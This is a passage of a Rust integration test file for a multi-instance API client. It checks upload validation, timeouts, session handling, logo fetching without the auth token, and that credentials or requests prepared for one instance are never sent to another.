        body.contains("filename=\"plan.png\""),
        "the file name is sanitised: {body}"
    );
    assert!(body.contains("Content-Type: image/png"));
    assert!(
        sent.body.windows(bytes.len()).any(|w| w == bytes),
        "the bytes are sent as is"
    );

    // Une partie mal formée est refusée avant tout envoi.
    let seen = server.requests().len();
    for parts in [
        vec![part("file", Some("x"), Some(&encoded), None)],
        vec![part("file", None, None, None)],
        vec![part("file", None, Some("not base64!"), None)],
        vec![part("", Some("x"), None, None)],
    ] {
        let mut post = request("POST", "/api/maps/1/image");
        post.body = Some(ApiBody::Multipart { parts });
        assert_eq!(
            f.shell.api_request(post).await.unwrap_err().code,
            ErrorCode::InvalidParams
        );
    }
    assert_eq!(server.requests().len(), seen);
}

#[tokio::test]
async fn no_answer_within_eight_seconds_is_a_timeout() {
    let server = instance_server("A", |request| {
        (request.target == "/api/slow").then(|| {
            std::thread::sleep(std::time::Duration::from_secs(10));
            Reply::new(200)
        })
    });
    let f = fixture();
    f.shell.add_instance(&server.url()).await.unwrap();
    let started = std::time::Instant::now();
    let error = f
        .shell
        .api_request(request("GET", "/api/slow"))
        .await
        .unwrap_err();
    assert_eq!(error.code, ErrorCode::Timeout);
    let elapsed = started.elapsed().as_secs_f32();
    assert!((7.5..9.5).contains(&elapsed), "{elapsed}");
}

#[tokio::test]
async fn nothing_works_without_an_active_instance() {
    let f = fixture();
    let state = f.shell.session_state();
    assert_eq!((state.instance_id, state.logged_in), (None, false));
    assert_eq!(
        f.shell
            .api_request(request("GET", "/api/me"))
            .await
            .unwrap_err()
            .code,
        ErrorCode::NoActiveInstance
    );
    assert_eq!(
        f.shell
            .login(&credentials("x"), active_id(&f).as_deref())
            .await
            .unwrap_err()
            .code,
        ErrorCode::NoActiveInstance
    );
    assert_eq!(
        f.shell.logout(None).unwrap_err().code,
        ErrorCode::NoActiveInstance
    );
    assert_eq!(
        f.shell.refresh_instance(None).await.unwrap_err().code,
        ErrorCode::NoActiveInstance
    );
    assert_eq!(
        f.shell.select_instance("nope").unwrap_err().code,
        ErrorCode::NotFound
    );
    let serialised = serde_json::to_value(f.shell.list_instances()).unwrap();
    assert_eq!(serialised["activeId"], Value::Null);
    assert_eq!(serialised["instances"], json!([]));
}

#[tokio::test]
async fn a_wrong_password_when_confirming_an_action_keeps_the_session() {
    let server = instance_server("A", |request| {
        (request.target == "/api/auth/reauthenticate").then(|| {
            Reply::json(401, json!({ "status": 401, "code": "invalid_credentials" }))
                .header("Content-Type", "application/problem+json")
        })
    });
    let f = fixture();
    logged_in(&f, &server).await;
    let mut post = request("POST", "/api/auth/reauthenticate");
    post.body = Some(ApiBody::Json {
        value: json!({ "password": "typo" }),
    });
    let answer = f.shell.api_request(post).await.unwrap();
    assert_eq!(answer.status, 401);
    assert!(!answer.session_ended);
    assert!(f.shell.session_state().logged_in);
}

#[tokio::test]
async fn a_request_prepared_for_another_instance_is_not_sent() {
    let a = instance_server("A", no_extra);
    let b = instance_server("B", no_extra);
    let f = fixture();
    let first = f.shell.add_instance(&a.url()).await.unwrap();
    let second = f.shell.add_instance(&b.url()).await.unwrap();
    f.shell.select_instance(&second.id).unwrap();
    let (seen_a, seen_b) = (a.requests().len(), b.requests().len());

    let mut late = request("GET", "/api/me");
    late.instance_id = Some(first.id);
    assert_eq!(
        f.shell.api_request(late).await.unwrap_err().code,
        ErrorCode::InstanceChanged
    );
    assert_eq!((a.requests().len(), b.requests().len()), (seen_a, seen_b));

    let mut current = request("GET", "/api/me");
    current.instance_id = Some(second.id);
    assert_eq!(f.shell.api_request(current).await.unwrap().status, 401);
}

#[tokio::test]
async fn a_long_export_may_ask_for_more_time() {
    let server = instance_server("A", |request| {
        (request.target == "/api/slow.pdf").then(|| {
            std::thread::sleep(std::time::Duration::from_secs(10));
            Reply::new(200)
                .header("Content-Type", "application/pdf")
                .body(b"%PDF".to_vec())
        })
    });
    let f = fixture();
    f.shell.add_instance(&server.url()).await.unwrap();
    let mut export = request("GET", "/api/slow.pdf");
    export.timeout_ms = Some(20_000);
    assert_eq!(f.shell.api_request(export).await.unwrap().status, 200);
}

#[tokio::test]
async fn a_write_without_a_body_is_announced_as_json() {
    let server = instance_server("A", |request| {
        (request.method == "DELETE").then(|| Reply::new(204))
    });
    let f = fixture();
    f.shell.add_instance(&server.url()).await.unwrap();
    f.shell
        .api_request(request("DELETE", "/api/events/1"))
        .await
        .unwrap();
    let sent = server.requests().pop().unwrap();
    assert_eq!(sent.header("content-type"), Some("application/json"));
    assert!(sent.body.is_empty());
}

#[tokio::test]
async fn the_logo_is_an_inert_image_read_without_the_token() {
    let server = TestServer::start(|request| {
        well_behaved(
            "A",
            &|r: &Recorded| match r.target.as_str() {
                "/api/instance" => {
                    let mut info = instance("A");
                    info["logo"] = json!("/api/files/logo");
                    Some(Reply::json(200, info))
                }
                "/api/files/logo" => Some(
                    Reply::new(200)
                        .header("Content-Type", "image/png")
                        .body(b"png".to_vec()),
                ),
                _ => None,
            },
            request,
        )
    });
    let f = fixture();
    let probe = f.shell.probe_instance(&server.url()).await.unwrap();
    let logo = probe.logo.unwrap();
    assert_eq!(
        (logo.mime_type.as_str(), logo.base64.as_str()),
        ("image/png", "cG5n")
    );
    let id = logged_in(&f, &server).await;
    assert!(f.shell.instance_logo(&id).await.unwrap().is_some());
    assert!(server
        .requests()
        .iter()
        .filter(|r| r.target == "/api/files/logo")
        .all(|r| r.header("authorization").is_none()));

    // Une page HTML servie à la place du logo n'est pas une image.
    let html = TestServer::start(|request| {
        if request.target == "/api/instance" {
            let mut info = instance("B");
            info["logo"] = json!("/api/files/logo");
            return Reply::json(200, info);
        }
        Reply::new(200)
            .header("Content-Type", "text/html")
            .body(b"<script></script>".to_vec())
    });
    let probe = f.shell.probe_instance(&html.url()).await.unwrap();
    assert_eq!(probe.logo, None);
}

/// CLI-14 : le mot de passe saisi pour une instance ne part pas vers celle choisie entre-temps.
#[tokio::test]
async fn credentials_prepared_for_another_instance_are_not_sent() {
    let a = instance_server("A", no_extra);
    let b = instance_server("B", no_extra);
    let f = fixture();
    let first = f.shell.add_instance(&a.url()).await.unwrap();
    let second = f.shell.add_instance(&b.url()).await.unwrap();
    f.shell.select_instance(&second.id).unwrap();
    let seen = (a.requests().len(), b.requests().len());

    for shown in [Some(first.id.as_str()), None] {
        let refused = f.shell.login(&credentials("correct horse"), shown).await;
        assert_eq!(refused.unwrap_err().code, ErrorCode::InstanceChanged);
    }
    assert_eq!((a.requests().len(), b.requests().len()), seen);
}

/// CLI-04 : l'état dit si la session de l'instance ACTIVE reste ouverte sur son serveur.
#[tokio::test]
async fn a_refused_revocation_is_reported_for_its_own_instance() {
    let a = instance_server("A", |request| {
        (request.target == "/api/auth/logout").then(|| Reply::json(503, json!({ "status": 503 })))
    });
    let b = instance_server("B", no_extra);
    let f = fixture();
    let first = logged_in(&f, &a).await;
    f.shell.logout(Some(&first)).unwrap();

    assert_eq!(f.shell.flush_pending_revocations().await.pending, 1);
    assert!(f.shell.session_state().revocation_pending);

    let second = f.shell.add_instance(&b.url()).await.unwrap();
    f.shell.select_instance(&second.id).unwrap();
    let state = f.shell.session_state();
    assert_eq!(
        (state.pending_revocations, state.revocation_pending),
        (1, false)
    );
}
